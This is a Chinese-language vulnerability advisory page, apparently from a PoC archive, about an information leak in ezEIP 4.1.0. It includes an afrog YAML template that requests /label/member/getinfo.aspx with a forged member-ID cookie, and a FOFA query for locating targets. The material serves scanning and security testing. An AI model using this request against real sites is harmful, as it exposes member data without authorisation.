---
title: 'ezeip-info-leakage: ezEIP 4.1.0 信息泄露漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: ezEIP
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/ezeip-info-leakage.yaml
biupoc_url: https://poc.biu.life/ti/PSv2aex0NjY8poXXxQyY9GK7jUaWgb-wsgjajsmKCXkXKFw1zO2xS4ER66gvuZxDlYUjEd-JyLvxOGqsomN1GfTmIN9_2KDV6nZSSkY
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/cms/ezEIP-4.1.0-%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/ezeip-leakage.yaml
- https://disk.scan.cm/All_wiki/%E4%BD%A9%E5%A5%87PeiQi-WIKI-POC-2021-7-20%E6%BC%8F%E6%B4%9E%E5%BA%93/PeiQi_Wiki/CMS%E6%BC%8F%E6%B4%9E/ezEIP/ezEIP%204.1.0%20%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md?hash=zE0KEPGJ
- https://github.com/Threekiii/Awesome-POC
- https://github.com/SleepingBag945/dddd/releases
- https://github.com/0day404/vulnerability-poc
- https://disk.scan.cm/All_wiki/Qingy%E5%AE%89%E5%85%A8%E6%BC%8F%E6%B4%9E%E5%BA%9320210715/Web%E5%AE%89%E5%85%A8/ezEIP/ezEIP%204.1.0%20%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E/ezEIP%204.1.0%20%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md?hash=zE0KEPGJ
---

# ezeip-info-leakage: ezEIP 4.1.0 信息泄露漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/PSv2aex0NjY8poXXxQyY9GK7jUaWgb-wsgjajsmKCXkXKFw1zO2xS4ER66gvuZxDlYUjEd-JyLvxOGqsomN1GfTmIN9_2KDV6nZSSkY) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ezEIP
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

ezEIP 4.1.0 存在信息泄露漏洞，通过遍历Cookie中的参数值获取敏感信息fofa: "ezEIP"

## PoC

```yaml
id: ezeip-info-leakage

info:
  name: ezEIP 4.1.0 信息泄露漏洞
  author: daffainfo
  severity: critical
  description: |-
    ezEIP 4.1.0 存在信息泄露漏洞，通过遍历Cookie中的参数值获取敏感信息
    fofa: "ezEIP"
  reference:
    - https://github.com/Threekiii/Awesome-POC/blob/master/CMS%E6%BC%8F%E6%B4%9E/ezEIP%204.1.0%20%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
  tags: ezeip,info,leakage
  created: 2023/11/14

rules:
  r0:
    request:
      method: GET
      path: /label/member/getinfo.aspx
      headers:
        Cookie: WHIR_USERINFOR=whir_mem_member_pid=1;
    expression: response.status == 200 && response.body.bcontains(b'"Key":') && response.body.bcontains(b'"Value":')
expression: r0()
```

独立文件：[`pocs/2025/2025_ezeip-info-leakage-ezeip-4-1-0-信息泄露漏洞.yaml`](../../pocs/2025/2025_ezeip-info-leakage-ezeip-4-1-0-信息泄露漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/ezeip-info-leakage.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/cms/ezEIP-4.1.0-%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/ezeip-leakage.yaml
- https://disk.scan.cm/All_wiki/%E4%BD%A9%E5%A5%87PeiQi-WIKI-POC-2021-7-20%E6%BC%8F%E6%B4%9E%E5%BA%93/PeiQi_Wiki/CMS%E6%BC%8F%E6%B4%9E/ezEIP/ezEIP%204.1.0%20%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md?hash=zE0KEPGJ
- https://github.com/Threekiii/Awesome-POC
- https://github.com/SleepingBag945/dddd/releases
- https://github.com/0day404/vulnerability-poc
- https://disk.scan.cm/All_wiki/Qingy%E5%AE%89%E5%85%A8%E6%BC%8F%E6%B4%9E%E5%BA%9320210715/Web%E5%AE%89%E5%85%A8/ezEIP/ezEIP%204.1.0%20%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E/ezEIP%204.1.0%20%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md?hash=zE0KEPGJ
